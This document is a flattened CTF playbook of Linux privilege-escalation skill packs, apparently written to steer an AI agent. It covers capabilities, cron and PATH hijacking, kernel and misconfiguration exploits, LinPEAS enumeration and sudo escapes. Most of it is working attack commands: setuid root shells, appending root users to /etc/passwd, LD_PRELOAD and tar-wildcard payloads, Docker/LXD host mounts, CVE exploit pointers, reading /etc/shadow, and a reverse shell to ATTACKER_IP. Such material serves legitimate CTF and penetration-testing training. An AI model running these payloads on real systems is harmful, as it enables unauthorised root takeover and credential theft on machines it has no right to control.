# privesc CTF Playbook

This playbook is a flat markdown conversion of vendored CTF skill packs.
Provenance and source commits are recorded in skills/PROVENANCE.md.
Use this strategy first; keep durable findings in notes.md and rely on the
pre-computed artifact triage for file facts before running repeated discovery.


## Source: Salman0x01-ctf-ai-agent-skills/instructions/host-linux/capabilities.md

---
name: capabilities
category: host-linux
triggers: ["getcap", "cap_setuid", "cap_dac_read_search", "cap_dac_override", "capabilities", "cap_chown", "cap_sys_admin", "cap_setgid", "ep permitted effective"]
tools: ["getcap", "setcap", "python", "perl", "tar", "gdb"]
priority: high
description: Enumerate Linux file capabilities and exploit cap_setuid, cap_dac_read_search, cap_dac_override and friends for privilege escalation.
---
# Linux Capabilities Privilege Escalation

## Trigger context
`getcap -r /` reveals a binary carrying a Linux capability such as `cap_setuid`, `cap_dac_read_search`, `cap_dac_override`, `cap_chown`, or `cap_sys_admin`, usually with the `+ep` (effective, permitted) flags. Capabilities grant a slice of root power without the SUID bit, and are easy to miss.

## Objective
Use a capability-bearing binary to become root directly (`cap_setuid`), read/overwrite root-only files (`cap_dac_read_search` / `cap_dac_override`), or otherwise convert the granted privilege into full root.

## Methodology (decision tree)
1. Enumerate capabilities filesystem-wide with `getcap -r /`.
2. Read the flags: `+ep` = capability is active for anyone running the binary; `+ei` needs the caller to already hold it (usually not exploitable). Focus on `+ep`.
3. Map capability -> technique:
   - `cap_setuid` -> the binary can call `setuid(0)`; if it's an interpreter (python/perl/ruby/php/node) or has a GTFOBins Capabilities entry, get a root shell.
   - `cap_dac_read_search` -> bypass read permission: exfil `/etc/shadow`, SSH keys, root files (then crack/reuse).
   - `cap_dac_override` -> bypass write permission: overwrite `/etc/passwd` or `/etc/shadow` to add a root user.
   - `cap_chown` / `cap_fowner` -> chown a file to yourself, then edit (e.g. `/etc/passwd`).
   - `cap_sys_admin`, `cap_sys_ptrace`, `cap_sys_module` -> powerful; mount abuse, ptrace-inject into a root process, or load a kernel module.
4. Execute the matching payload and verify uid.

## Commands & payloads
```bash
# --- Enumerate ---
getcap -r / 2>/dev/null                    # all capabilities
/usr/sbin/getpcaps $$ 2>/dev/null           # caps of current process
grep -r cap /etc/security/capability.conf 2>/dev/null

# --- cap_setuid on an interpreter: instant root ---
# e.g. getcap shows: /usr/bin/python3.8 = cap_setuid+ep
./python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'
perl -e 'use POSIX qw(setuid); setuid(0); exec "/bin/bash";'    # perl w/ cap_setuid
php -r 'posix_setuid(0); system("/bin/bash");'                  # php
ruby -e 'Process::Sys.setuid(0); exec "/bin/bash"'              # ruby
node -e 'process.setuid(0); require("child_process").execSync("/bin/bash",{stdio:"inherit"})'

# --- cap_setuid on gdb ---
gdb -nx -ex 'python import os; os.setuid(0)' -ex '!/bin/bash' -ex quit

# --- cap_dac_read_search: read any file (e.g. /etc/shadow) ---
# tar has a Capabilities entry: it can read root-only files
./tar xf /etc/shadow -O 2>/dev/null || ./tar cf shadow.tar /etc/shadow  # then extract & read
# python with cap_dac_read_search:
python3 -c 'print(open("/etc/shadow").read())'                 # if binary carries the cap
# Then unshadow + crack:  unshadow passwd.copy shadow.copy > h ; john/hashcat

# --- cap_dac_override: overwrite a protected file -> add root user ---
# openssl passwd -1 -salt xx pass  => hash; append to /etc/passwd
python3 -c 'open("/etc/passwd","a").write("hacker:$1$xx$H...:0:0:root:/root:/bin/bash\n")'
su hacker           # password: pass  -> root

# --- cap_chown / cap_fowner: take ownership then edit ---
./chown_binary $(whoami) /etc/passwd   # then edit /etc/passwd to add uid 0 user

# --- cap_sys_ptrace (+ a root process): inject shellcode into a root PID ---
# use gdb/injectso to attach to a root-owned process and run execve("/bin/sh").
```

## Branching logic
- Interpreter/tool with `cap_setuid+ep` -> shortest path; `setuid(0)` then shell.
- `cap_setuid` on a custom binary with no shell-out -> check GTFOBins Capabilities entry; if none, it may still `setuid` then exec something you influence (PATH/args).
- `cap_dac_read_search` only (read, not write) -> harvest `/etc/shadow` + SSH keys; crack or reuse rather than direct shell.
- `cap_dac_override` (write) -> overwrite `/etc/passwd` (add root user) or a root cron/script.
- `+ei` / `+i` flags -> generally NOT exploitable by an unprivileged caller; note and move on.
- `cap_sys_admin`/`cap_sys_module` -> heavier: mount namespaces, or `insmod` a malicious module. Try the lighter caps first.
- Capability present but binary refuses to drop privs into a shell -> combine with LD_PRELOAD/PATH if it shells out.

## Common pitfalls
- Confusing `+ep` (exploitable) with `+ei`/`+p` (needs pre-held cap) — read the flags.
- `cap_setuid` alone does not change euid automatically; you must actually CALL `setuid(0)` in the payload. Just running the binary does nothing.
- Forgetting that `cap_dac_read_search` gives READ only — you can't overwrite `/etc/passwd` with it; use `cap_dac_override`/`cap_chown` for writes.
- Wrong interpreter version path: use the exact binary getcap reported (e.g. `python3.8`, not `python`).
- Ambient/inherited caps (`getpcaps`) are different from file caps; don't confuse process caps with file caps.
- On some systems `getcap` isn't installed — fall back to `find / -type f -exec getcap {} \;` after locating a getcap, or read the extended attribute.

## Proof / verification
- `id` shows `uid=0(root)` after `setuid(0)`.
- For read caps: you successfully print `/etc/shadow` (root-only, mode 640/000).
- For write caps: `su` into the injected root account, or the modified file shows your change and a login works.

## Cross-references
- `suid-sgid.md` — capabilities are the SUID-less cousin; same GTFOBins tools.
- `sudo-gtfobins.md` — GTFOBins lookups and LD_PRELOAD chaining.
- `kernel-and-misc-privesc.md` — writable /etc/passwd technique detail, container caps.

## Credible sources
- HackTricks Linux capabilities: https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/linux-capabilities.html
- GTFOBins (Capabilities function): https://gtfobins.github.io/
- man capabilities(7): https://man7.org/linux/man-pages/man7/capabilities.7.html
- PayloadsAllTheThings capabilities: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Linux%20-%20Privilege%20Escalation.md

## Source: Salman0x01-ctf-ai-agent-skills/instructions/host-linux/cron-path-hijack.md

---
name: cron-path-hijack
category: host-linux
triggers: ["writable cron", "crontab", "cron.d", "wildcard injection", "tar wildcard", "PATH hijack", "writable PATH dir", "pspy root job", "scheduled task"]
tools: ["pspy", "crontab", "find", "ls", "tar", "rsync"]
priority: high
description: Escalate via root cron jobs — writable scripts, PATH hijacking, and wildcard (tar/rsync/chown) injection.
---
# Cron Jobs & PATH / Wildcard Hijacking

## Trigger context
A root-owned scheduled job (cron, systemd timer, or a custom loop caught by `pspy`) runs on a schedule and touches something you control: a writable script, a script that calls binaries by relative name, or a command using a shell wildcard (`*`) over a directory you can write to.

## Objective
Get code executed in the context of the job's owner (usually root) by controlling what the scheduled command reads or runs.

## Methodology (decision tree)
1. Enumerate all scheduled work and, crucially, watch it live with `pspy` (cron entries can be root-only unreadable but still visible as running processes).
2. For each root job identify the weak link:
   - The script file itself is writable by you -> overwrite/append a payload.
   - The script is not writable but calls a program by bare name AND the crontab sets a PATH that includes (or you can prepend) a writable dir -> PATH hijack.
   - The command runs `tar`/`rsync`/`chown`/`chmod`/`zip` with a `*` over a directory you can write files into -> wildcard argument injection.
   - The script `source`s / reads a config or file in a writable dir -> poison that.
3. Plant the payload, wait for the next tick, collect root.

## Commands & payloads
```bash
# --- Enumerate scheduled jobs ---
cat /etc/crontab; ls -la /etc/cron.d/ /etc/cron.daily/ /etc/cron.hourly/ /etc/cron.weekly/
crontab -l 2>/dev/null; ls -la /var/spool/cron/ /var/spool/cron/crontabs/ 2>/dev/null
systemctl list-timers --all; ls -la /etc/systemd/system/*.timer 2>/dev/null
# LIVE watch (best): reveals hidden/relative-path jobs
./pspy64 -pf -i 1000

# --- 1) Writable cron script: just append a reverse/rootbash payload ---
ls -la /path/to/cronscript.sh                      # confirm you can write
echo 'cp /bin/bash /tmp/rb && chmod +s /tmp/rb' >> /path/to/cronscript.sh
# wait one tick, then:
/tmp/rb -p        # -> euid 0
# or reverse shell:
echo 'bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1' >> /path/to/cronscript.sh

# --- 2) PATH hijack: crontab has PATH=/home/user:/usr/bin and job calls `backup` by name ---
cat /etc/crontab | grep -i PATH                     # note writable dirs listed first
cd /the/writable/PATH/dir
cat > backup <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rb; chmod +s /tmp/rb
EOF
chmod +x backup                                     # cron runs OUR backup as root

# --- 3) Wildcard injection: root runs `tar -czf /bak/a.tgz *` inside /srv/data ---
cd /srv/data                                        # a dir you can write to
echo 'cp /bin/bash /tmp/rb; chmod +s /tmp/rb' > shell.sh
touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh shell.sh'     # tar treats these filenames as options
# next run executes shell.sh as root -> /tmp/rb -p

# --- Wildcard injection: rsync ---
touch -- '-e sh shell.sh'                            # rsync ... * picks up -e (remote shell)

# --- Wildcard injection: chown/chmod with * (reference-file trick) ---
# root runs: chown -R root:root *   -> you cannot inject, but:
# root runs: chown --reference=... or a chmod * -> use a crafted filename option similarly.
```

## Branching logic
- Script writable -> simplest path; append payload (SUID bash for a stable local root, or a reverse shell).
- Script not writable but references a bare command name -> check the effective PATH of the job (from `/etc/crontab`, the script's own `PATH=` line, or the systemd unit). If a writable dir precedes the real one, PATH hijack.
- Command uses `*` -> identify the exact program: `tar`->`--checkpoint-action`, `rsync`->`-e`, `7z`/`zip`->`@listfile` / `-i@`, `chmod`/`chown`->limited. Create files whose NAMES are the injected options.
- Only a systemd timer -> check whether the executed unit's `ExecStart` script or its `WorkingDirectory` is writable; same three sub-cases apply.
- Job runs as a non-root user -> still useful for lateral movement; re-enumerate as that user.
- Writable directory that is itself IN root's default PATH (rare misconfig) -> drop a binary named like a common command root runs interactively.

## Common pitfalls
- Not using `pspy` — many CTF cron jobs live in root-only files you can't `cat`; you only see them as processes.
- Wrong working directory: the wildcard trick only works if the job's `cd`/`WorkingDirectory` is the dir you wrote into. Confirm with pspy's shown cwd/command.
- Reverse shell that dies before you catch it — prefer SUID-bash for reliability, add the reverse shell as backup.
- Editing a script and breaking its syntax so it errors before your line — append, don't mangle; put your payload on its own line.
- Assuming the tick interval; a `@daily`/weekly job may not fire during your session. Prefer the fastest-firing job or one you can trigger.
- `--checkpoint` filenames must be created with `touch --` so the leading `-` is not parsed as an option to touch itself.

## Proof / verification
- After a tick: `ls -la /tmp/rb` shows `-rwsr-sr-x root root`; `/tmp/rb -p` gives `euid=0`.
- Or your listener catches a root reverse shell (`id` -> uid=0).
- Confirm the job actually ran (pspy shows it, or your marker file's mtime updated) before declaring failure.

## Cross-references
- `linux-enum-linpeas.md` — running pspy and enumerating cron.
- `suid-sgid.md` — PATH-hijack mechanics shared with SUID binaries.
- `sudo-gtfobins.md` — writable-script trick reused for sudo-allowed scripts.

## Credible sources
- HackTricks cron/scheduled jobs: https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html
- HackTricks wildcard (Spare tricks) & tar/rsync: https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/wildcards-spare-tricks.html
- pspy: https://github.com/DominicBreuker/pspy
- DefenseCode "Unix wildcards gone wild" (tar/rsync/chown): https://www.exploit-db.com/papers/33930

## Source: Salman0x01-ctf-ai-agent-skills/instructions/host-linux/kernel-and-misc-privesc.md

---
name: kernel-and-misc-privesc
category: host-linux
triggers: ["uname -a", "old kernel", "DirtyCow", "DirtyPipe", "PwnKit", "pkexec", "docker group", "lxd group", "NFS no_root_squash", "writable /etc/passwd", "python library hijack", "kernel exploit"]
tools: ["uname", "searchsploit", "gcc", "docker", "lxc", "openssl", "getcap"]
priority: high
description: Kernel-version-to-exploit mapping plus high-value misconfigs — pkexec, docker/lxd groups, NFS no_root_squash, writable /etc/passwd, library hijacking.
---
# Kernel Exploits & Miscellaneous Privesc

## Trigger context
Enumeration surfaced an old kernel/distro, a vulnerable setuid helper (pkexec/polkit), membership in a dangerous group (docker/lxd/disk), an NFS export with `no_root_squash`, a writable `/etc/passwd`, or a root-run Python/program that imports a module from a writable path. These are the "everything else" escalation routes when sudo/SUID/caps/cron come up empty.

## Objective
Escalate to root using either a kernel/userspace CVE matched to the running versions, or a specific host misconfiguration.

## Methodology (decision tree)
1. Record versions: `uname -a`, `cat /etc/os-release`, `sudo --version`, `pkexec --version`, `dpkg -l | grep -iE 'libc|polkit|sudo'`.
2. Prefer MISCONFIGS over kernel exploits (kernel exploits can panic the box). Check in this order: writable /etc/passwd, dangerous group membership, NFS no_root_squash, library hijack, then pkexec/polkit, then kernel LPE.
3. Match versions to known CVEs (table below). Confirm the box isn't patched (distro backports) before firing.
4. Compile on-target when possible (arch/libc must match); test in a non-panic way first.

## Commands & payloads
```bash
# --- Version recon ---
uname -a; cat /etc/os-release; pkexec --version; sudo --version | head -1
searchsploit linux kernel $(uname -r | cut -d- -f1)     # offline exploit DB match

# --- Writable /etc/passwd: add a root user ---
ls -la /etc/passwd                                       # must be writable by you
openssl passwd -1 -salt xx pass123                        # -> $1$xx$....  hash
echo 'r00t:$1$xx$HASHHERE:0:0:root:/root:/bin/bash' >> /etc/passwd
su r00t     # password: pass123  -> uid=0
# If passwd is readable but has an empty 2nd field for root and no shadow: even easier.

# --- Docker group: mount host / as root inside a container ---
id | grep -q docker && docker run -v /:/mnt --rm -it alpine chroot /mnt sh
# then you are root on the host filesystem (edit /mnt/etc/passwd or read /root).

# --- LXD/LXC group: privileged container mounting host / ---
# (build/import a minimal alpine image, then:)
lxc init myimg r00t -c security.privileged=true
lxc config device add r00t disk source=/ path=/mnt/root recursive=true
lxc start r00t; lxc exec r00t /bin/sh    # /mnt/root is host / as root

# --- NFS no_root_squash: create a SUID-root binary from the client ---
showmount -e TARGET_IP                                    # find exports; look for no_root_squash
mount -t nfs TARGET_IP:/export /mnt/nfs                    # mount as ROOT on your attacker box
cat > /mnt/nfs/rootbash.c <<'EOF'
#include <unistd.h>
int main(){ setuid(0); setgid(0); execl("/bin/bash","bash","-p",0); }
EOF
gcc /mnt/nfs/rootbash.c -o /mnt/nfs/rootbash && chmod +s /mnt/nfs/rootbash   # owned root, SUID
# back on the target (low-priv), the file is SUID-root:
/export/rootbash -p

# --- Python / library hijack: root runs a script that imports a module from a writable dir ---
python3 -c 'import sys; print(sys.path)'                  # find a writable, earlier-in-path dir
# drop a malicious module named like the imported one:
echo 'import os; os.setuid(0); os.system("cp /bin/bash /tmp/rb; chmod +s /tmp/rb")' > /writable/os_helper.py
# also: writable .pth files, PYTHONPATH env kept via sudo, or writable site-packages.

# --- PwnKit  CVE-2021-4034 (pkexec, polkit) — no args needed, very reliable ---
# git clone https://github.com/ly4k/PwnKit ; ./PwnKit    (or berdav/CVE-2021-4034: make; ./cve-2021-4034)
pkexec --version                                          # <=0.120 typically vulnerable

# --- DirtyPipe  CVE-2022-0847 (kernel 5.8 – 5.16.11/5.15.25/5.10.102) ---
# overwrite a read-only file (e.g. /etc/passwd) or hijack a SUID binary's page cache.
# exploit-db 50808 / AlexisAhmed/CVE-2022-0847-DirtyPipe-Exploits

# --- DirtyCow  CVE-2016-5195 (kernel < 4.8.3 roughly) ---
# firefart variant overwrites /etc/passwd:  gcc -pthread dirty.c -o dirty -lcrypt ; ./dirty
```

## Branching logic
- `/etc/passwd` writable -> do this first; it's instant, reliable, no compiling.
- In `docker`/`lxd`/`lxc` group -> container-escape to host root (no kernel exploit risk).
- In `disk` group -> read/write raw device: `debugfs /dev/sdaX` to read /root or edit /etc/shadow.
- NFS export with `no_root_squash` and you have root on the CLIENT side -> plant a SUID binary.
- Root cron/service runs a Python/Node/Ruby script importing from a writable dir or with `PYTHONPATH` preserved -> library hijack (chains with cron-path-hijack).
- pkexec present and polkit unpatched -> PwnKit (self-contained, no network, works across many distros).
- Only an old KERNEL left -> match CVE precisely (DirtyPipe/DirtyCow/OverlayFS CVE-2023-2640 & CVE-2023-32629 on Ubuntu, Looney Tunables CVE-2023-4911 glibc). Treat as last resort due to panic risk.

## Common pitfalls
- Kernel exploits can crash the target — snapshot/note before firing, and avoid on shared/production-like boxes; prefer misconfigs.
- Version string vs patch level: Ubuntu/RHEL backport fixes, so a "vulnerable" `uname` may be patched. Check the package changelog / use a PoC that self-checks.
- Wrong compiler flags/arch: match `file /bin/ls`, use `-static` if target libc differs, compile on-target when you can.
- Writable /etc/passwd hash format: the second field must be a valid crypt hash (use `openssl passwd -1` or `-6`); a malformed field locks the account.
- Docker/lxd escapes need the daemon actually running and reachable (`docker ps`, `lxc list`); group membership alone isn't enough if the socket is gone.
- NFS trick requires ROOT on the mounting client — you make the SUID file there; the target only executes it.
- Python hijack: your malicious module must appear EARLIER in `sys.path` than the real one, and the script must run as root.

## Proof / verification
- `id` -> `uid=0(root)`, or `/tmp/rb -p` gives an euid-0 shell; `cat /root/root.txt`.
- For container escapes, confirm you're reading the HOST `/root`, not the container's.
- For kernel PoCs, only claim success on an actual root shell — a crash/hang is failure, not proof.

## Cross-references
- `linux-enum-linpeas.md` — version recon and group/mount enumeration.
- `capabilities.md` — writable /etc/passwd via cap_dac_override; container caps.
- `cron-path-hijack.md` — library hijack chains with root-run scheduled scripts.
- `sudo-gtfobins.md` — sudo/pkexec CVEs and env-preservation.

## Credible sources
- HackTricks Linux privesc (kernel, groups, NFS): https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html
- HackTricks interesting groups (docker/lxd/disk): https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/interesting-groups-linux-pe/index.html
- PwnKit CVE-2021-4034 (Qualys): https://www.qualys.com/2022/01/25/cve-2021-4034/pwnkit.txt
- DirtyPipe CVE-2022-0847: https://dirtypipe.cm4all.com/
- DirtyCow CVE-2016-5195: https://dirtycow.ninja/
- NFS no_root_squash: https://book.hacktricks.wiki/en/network-services-pentesting/nfs-service-pentesting.html

## Source: Salman0x01-ctf-ai-agent-skills/instructions/host-linux/linux-enum-linpeas.md

---
name: linux-enum-linpeas
category: host-linux
triggers: ["low-priv shell", "linpeas", "LinEnum", "pspy", "initial enumeration", "privesc enumeration", "what can I do as this user", "www-data shell"]
tools: ["linpeas.sh", "pspy", "LinEnum.sh", "linux-smart-enumeration (lse.sh)", "find", "sudo", "getcap", "curl", "wget"]
priority: high
description: First-move enumeration on a fresh low-priv Linux shell using automated tools plus a manual checklist, and how to triage the output.
---
# Linux Enumeration with LinPEAS / pspy / Manual Checklist

## Trigger context
You have just obtained an unprivileged shell (e.g. `www-data`, `user`, a service account) on a Linux host and need to find a path to root. Use this as the FIRST step of every Linux privesc engagement: it produces the leads that the other host-linux instructions (sudo-gtfobins, suid-sgid, cron-path-hijack, capabilities, kernel-and-misc-privesc) act on.

## Objective
Collect every privesc-relevant fact about the host quickly and reliably, then prioritise the findings into an ordered attack plan. Automated tools give breadth; a manual checklist guarantees you never miss the cheap wins even when tooling cannot be uploaded.

## Methodology (decision tree)
1. Stabilise the shell first (`python3 -c 'import pty;pty.spawn("/bin/bash")'`, then `Ctrl-Z`, `stty raw -echo; fg`). A broken TTY hides interactive escapes.
2. Identify yourself: `id`, `whoami`, `hostname`, `uname -a`, `cat /etc/os-release`, `sudo -l`.
3. Can you upload tools?
   - Yes -> run `linpeas.sh` (broad automated sweep) and leave `pspy` running in the background to catch cron/root processes.
   - No (no egress, no writable dir) -> fall back to the manual checklist below; it needs only coreutils.
4. Triage linpeas output by colour (see Branching logic), then hand each lead to the matching specialised instruction.
5. If nothing obvious, re-run enum as any newly obtained user — privesc is often lateral (user A -> user B -> root).

## Commands & payloads
```bash
# --- Get the tools onto the box ---
# Preferred: run in memory, nothing touches disk
curl -L https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | sh
# Or transfer + run with all checks (best for CTF; runs pspy-like 1-min proc scan, deep cred search)
wget http://ATTACKER_IP:8000/linpeas.sh -O /tmp/lp.sh && chmod +x /tmp/lp.sh && /tmp/lp.sh -a | tee /tmp/lp.txt
# Stealth / no-disk-writes, superfast:
./linpeas.sh -s
# Serve files from your attacker box:
python3 -m http.server 8000

# --- pspy: watch cron jobs and root processes without root ---
wget http://ATTACKER_IP:8000/pspy64 -O /tmp/pspy && chmod +x /tmp/pspy && /tmp/pspy -pf -i 1000
# Leave it running in a second shell/tmux while you enumerate; it reveals timed root jobs.

# --- Alternatives if linpeas is flagged/blocked ---
./lse.sh -l1        # linux-smart-enumeration, level 1 = interesting only
./LinEnum.sh -t     # thorough

# --- MANUAL CHECKLIST (coreutils only) ---
id; sudo -l 2>/dev/null                                  # sudo rights (see sudo-gtfobins)
find / -perm -4000 -type f 2>/dev/null                   # SUID (see suid-sgid)
find / -perm -2000 -type f 2>/dev/null                   # SGID
getcap -r / 2>/dev/null                                  # capabilities (see capabilities)
cat /etc/crontab; ls -la /etc/cron.*; ls -la /var/spool/cron 2>/dev/null   # cron (see cron-path-hijack)
find / -writable -type d 2>/dev/null | grep -vE '^/proc|^/sys'             # writable dirs
find / -writable ! -path "/proc/*" -type f 2>/dev/null | grep -vE '/sys/'  # writable files
ls -la /etc/passwd /etc/shadow                           # writable passwd? readable shadow?
echo $PATH                                               # PATH hijack surface
grep -RiE 'password|passwd|secret|api[_-]?key|token' /var/www /home /opt /etc 2>/dev/null | head
find / -name "*.bak" -o -name "id_rsa" -o -name "*.kdbx" 2>/dev/null       # creds/keys
cat ~/.bash_history ~/.*_history 2>/dev/null; env         # history + leaked env creds
netstat -tulpn 2>/dev/null || ss -tulpn                   # internal-only services to pivot to
mount; cat /etc/fstab                                     # nfs no_root_squash, noexec, creds in fstab
ps aux --forest                                           # root-run apps to target
dpkg -l 2>/dev/null | grep -iE 'sudo|polkit|pkexec'       # versions for known CVEs
```

## Branching logic
- LinPEAS colour legend — triage in this order:
  - **RED/YELLOW background = ~95% a confirmed PE vector.** Act on these first.
  - **RED = interesting / likely relevant** (unusual perms, versions, files). Investigate second.
  - Green = normal/secure; blue = no-login users & mounts; light-cyan = users WITH a shell; magenta = your current user. Don't waste time on green.
- Map each finding to its instruction:
  - `sudo -l` output present -> **sudo-gtfobins**.
  - SUID/SGID binary in the list -> **suid-sgid**.
  - Writable cron script, wildcard, or PATH dir hit by root -> **cron-path-hijack**.
  - `cap_setuid`, `cap_dac_read_search`, etc. -> **capabilities**.
  - Old kernel / vulnerable pkexec, sudo, polkit / docker+lxd group / NFS no_root_squash / writable /etc/passwd -> **kernel-and-misc-privesc**.
- No egress? Everything is manual. No writable+exec dir? Look for one with `noexec`-free mount (`mount | grep -v noexec`), or run scripts via interpreter you already have (`bash script.sh`, `python3`).

## Common pitfalls
- Forgetting to background `pspy` — many boxes hinge on a root cron that only fires once a minute; you must be watching.
- Running linpeas without `-a` in a CTF and missing the deep credential/regex search.
- Uploading to a `noexec` mount (often `/tmp`, `/dev/shm`); test with a tiny script or run via `bash file`.
- Trusting `find ... -perm -4000` alone — also check SGID (`-2000`) and capabilities; some boxes have no SUID path at all.
- Not re-enumerating after each user pivot. The `sudo -l` of user B is invisible from user A.
- Piping to `sh` when the escape needs `bash` features.

## Proof / verification
- Save a copy of raw output (`| tee /tmp/lp.txt`) so you can re-grep offline.
- Before claiming a vector, confirm the prerequisite by hand (e.g. `ls -la` the file linpeas said is writable; `sudo -l` really lists the binary). Automated tools produce false positives.
- Success condition for this phase: an ordered list of candidate vectors, each tied to a specific follow-up instruction.

## Cross-references
- `sudo-gtfobins.md` — exploit `sudo -l` results.
- `suid-sgid.md` — exploit SUID/SGID binaries.
- `cron-path-hijack.md` — exploit cron & PATH findings from pspy.
- `capabilities.md` — exploit `getcap` results.
- `kernel-and-misc-privesc.md` — kernel CVEs, docker/lxd, NFS, /etc/passwd.

## Credible sources
- LinPEAS / PEASS-ng: https://github.com/peass-ng/PEASS-ng/tree/master/linPEAS
- pspy: https://github.com/DominicBreuker/pspy
- linux-smart-enumeration: https://github.com/diego-treitos/linux-smart-enumeration
- LinEnum: https://github.com/rebootuser/LinEnum
- HackTricks Linux Privilege Escalation: https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html
- GTFOBins: https://gtfobins.github.io/

## Source: Salman0x01-ctf-ai-agent-skills/instructions/host-linux/sudo-gtfobins.md

---
name: sudo-gtfobins
category: host-linux
triggers: ["sudo -l", "NOPASSWD", "GTFOBins", "sudo allowed command", "env_keep", "LD_PRELOAD", "Baron Samedit", "sudoedit", "sudo version"]
tools: ["sudo", "GTFOBins", "gcc", "searchsploit"]
priority: high
description: Turn sudo -l output into a root shell via GTFOBins escapes, env/LD_PRELOAD abuse, or a sudo CVE.
---
# Sudo Privilege Escalation (GTFOBins + CVEs)

## Trigger context
`sudo -l` lists one or more commands the current user may run as root (often `NOPASSWD:`), OR a vulnerable `sudo` version is installed. This is one of the highest-yield Linux privesc vectors.

## Objective
Escalate from the current user to root (or another target user) by abusing a permitted sudo command, a preserved environment variable, or a sudo binary vulnerability.

## Methodology (decision tree)
1. Run `sudo -l`. Read it carefully for: the runas user `(root)` / `(ALL)`, `NOPASSWD`, the exact command path, wildcards, and the `env_keep` / `env_reset` / `SETENV` flags in the `Defaults` line.
2. For each allowed binary -> look it up on GTFOBins under the **Sudo** function. If it has an entry, use that escape.
3. No GTFOBins entry, but `env_keep+=LD_PRELOAD` / `LD_LIBRARY_PATH` is set -> use the LD_PRELOAD shared-object trick.
4. Command runs a script/binary you can write to, or calls sub-binaries by relative name -> PATH / wildcard / script-content abuse.
5. Nothing exploitable in the rules -> check the sudo VERSION (`sudo --version`) against known CVEs (Baron Samedit, sudoedit, sudo<1.8.28 runas `-u#-1`).

## Commands & payloads
```bash
sudo -l                      # enumerate
sudo --version | head -1     # version for CVE matching

# --- Direct GTFOBins Sudo escapes (run the allowed binary AS root) ---
sudo find . -exec /bin/sh \; -quit          # find
sudo vim -c ':!/bin/sh'                       # vim  (or :shell)
sudo less /etc/profile        # then type: !/bin/sh
sudo awk 'BEGIN {system("/bin/sh")}'          # awk
sudo env /bin/sh                              # env
sudo python3 -c 'import os; os.system("/bin/sh")'   # python
sudo perl -e 'exec "/bin/sh";'                # perl
sudo nmap --interactive       # (old nmap) then: !sh
sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh   # tar
sudo man man                  # then: !/bin/sh
sudo apt-get changelog apt    # then: !/bin/sh   (also apt update -o APT::Update::Pre-Invoke...)
# Read-only sudo (e.g. sudo cat/less arbitrary file): read /etc/shadow, then crack.

# --- Wildcard / no-argument-restriction: run any command ---
sudo /usr/bin/something *      # if * is unquoted you may inject args/paths

# --- LD_PRELOAD (needs env_keep+=LD_PRELOAD, and a sudo-runnable binary) ---
cat > /tmp/x.c <<'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
void _init(){ unsetenv("LD_PRELOAD"); setgid(0); setuid(0); system("/bin/bash -p"); }
EOF
gcc -fPIC -shared -o /tmp/x.so /tmp/x.c -nostartfiles
sudo LD_PRELOAD=/tmp/x.so <any-allowed-binary>   # e.g. sudo LD_PRELOAD=/tmp/x.so apache2

# --- LD_LIBRARY_PATH variant (env_keep+=LD_LIBRARY_PATH) ---
# Compile a .so exporting a function the allowed binary loads; place dir first in LD_LIBRARY_PATH.

# --- Baron Samedit  CVE-2021-3156 (sudo 1.8.2-1.8.31p2, 1.9.0-1.9.5p1) ---
sudoedit -s '\' $(python3 -c 'print("A"*1000)')   # crash => vulnerable; use public exploit for shell
# git clone https://github.com/blasty/CVE-2021-3156 ; make ; ./sudo-hax-me-a-sandwich

# --- sudoedit arbitrary file  CVE-2023-22809 (sudo 1.8.0-1.9.12p1) ---
# If sudo -l allows sudoedit on some file:
EDITOR='vim -- /etc/sudoers' sudoedit /path/allowed/file   # edit a file NOT in the rule

# --- runas -1 bypass  CVE-2019-14287 (sudo < 1.8.28), rule like (ALL, !root) ---
sudo -u#-1 /bin/bash        # -1/4294967295 maps to root
```

## Branching logic
- `(root) NOPASSWD: <binary>` + GTFOBins Sudo entry -> instant shell, no password needed.
- Password required and unknown -> pivot to LD_PRELOAD only if `env_keep` allows it, else target a sudo CVE (no password needed for Baron Samedit / PwnKit-style bugs).
- Allowed command is a script you can edit -> just put `/bin/bash -p` inside it and run via sudo.
- Allowed command calls another binary by name (no absolute path) and `secure_path` is absent -> PATH hijack: prepend a writable dir with your fake binary.
- Runas is a non-root user -> escalate laterally first, then re-enumerate that user's `sudo -l`.
- Read-only primitive (cat/head/less on any file) -> exfil `/etc/shadow`, SSH keys, or root-owned config with creds instead of a direct shell.

## Common pitfalls
- `secure_path` in Defaults neutralises PATH hijacking for sudo — check the Defaults line before betting on it.
- Missing `-p` on the spawned bash drops privileges back (bash resets euid without `-p`).
- LD_PRELOAD does nothing unless `env_keep` actually preserves it; `env_reset` (the default) strips it.
- GTFOBins Sudo and SUID payloads differ — the SUID ones add `-p`; don't cross them up.
- Version-string CVE matching is necessary but not sufficient; distros backport patches. Confirm with a crash test or a proof exploit, and check the OS package version too.
- Wildcards in the sudoers rule may be more restrictive than they look; test argument injection carefully.

## Proof / verification
- Success = `id` shows `uid=0(root)` (or the target uid) in the spawned shell.
- For CVEs, a crash/hang on the probe indicates vulnerability; only claim exploitation after you get a uid=0 shell.
- Grab `/etc/shadow` or write to a root-only file as independent proof.

## Cross-references
- `suid-sgid.md` — the same GTFOBins binaries, SUID variant (`-p`).
- `cron-path-hijack.md` — PATH hijack mechanics reused when `secure_path` is absent.
- `kernel-and-misc-privesc.md` — PwnKit (pkexec) and other setuid-helper CVEs.
- `linux-enum-linpeas.md` — where the `sudo -l` finding comes from.

## Credible sources
- GTFOBins (Sudo function): https://gtfobins.github.io/
- HackTricks sudo/GTFOBins abuse: https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html
- CVE-2021-3156 Baron Samedit (Qualys): https://www.qualys.com/2021/01/26/cve-2021-3156/baron-samedit-heap-based-overflow-sudo.txt
